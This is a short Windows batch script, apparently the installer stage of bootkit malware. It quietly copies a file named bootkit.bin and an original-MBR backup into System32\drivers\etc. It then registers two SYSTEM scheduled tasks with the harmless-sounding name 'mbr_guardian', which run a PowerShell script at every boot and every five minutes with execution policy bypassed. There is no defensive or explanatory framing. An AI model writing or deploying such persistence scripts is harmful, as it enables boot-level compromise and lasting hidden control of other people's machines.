@echo off
copy /Y C:\hives\bootkit.bin        C:\Windows\System32\drivers\etc\bootkit.bin   >nul 2>&1
copy /Y C:\hives\mbr_orig.bin       C:\Windows\System32\drivers\etc\mbr_orig.bin  >nul 2>&1
schtasks /create /tn mbr_guardian_boot /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\mbr_guardian.ps1" /sc onstart /ru SYSTEM /f
schtasks /create /tn mbr_guardian_periodic /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\mbr_guardian.ps1" /sc minute /mo 5 /ru SYSTEM /f
schtasks /run /tn mbr_guardian_boot
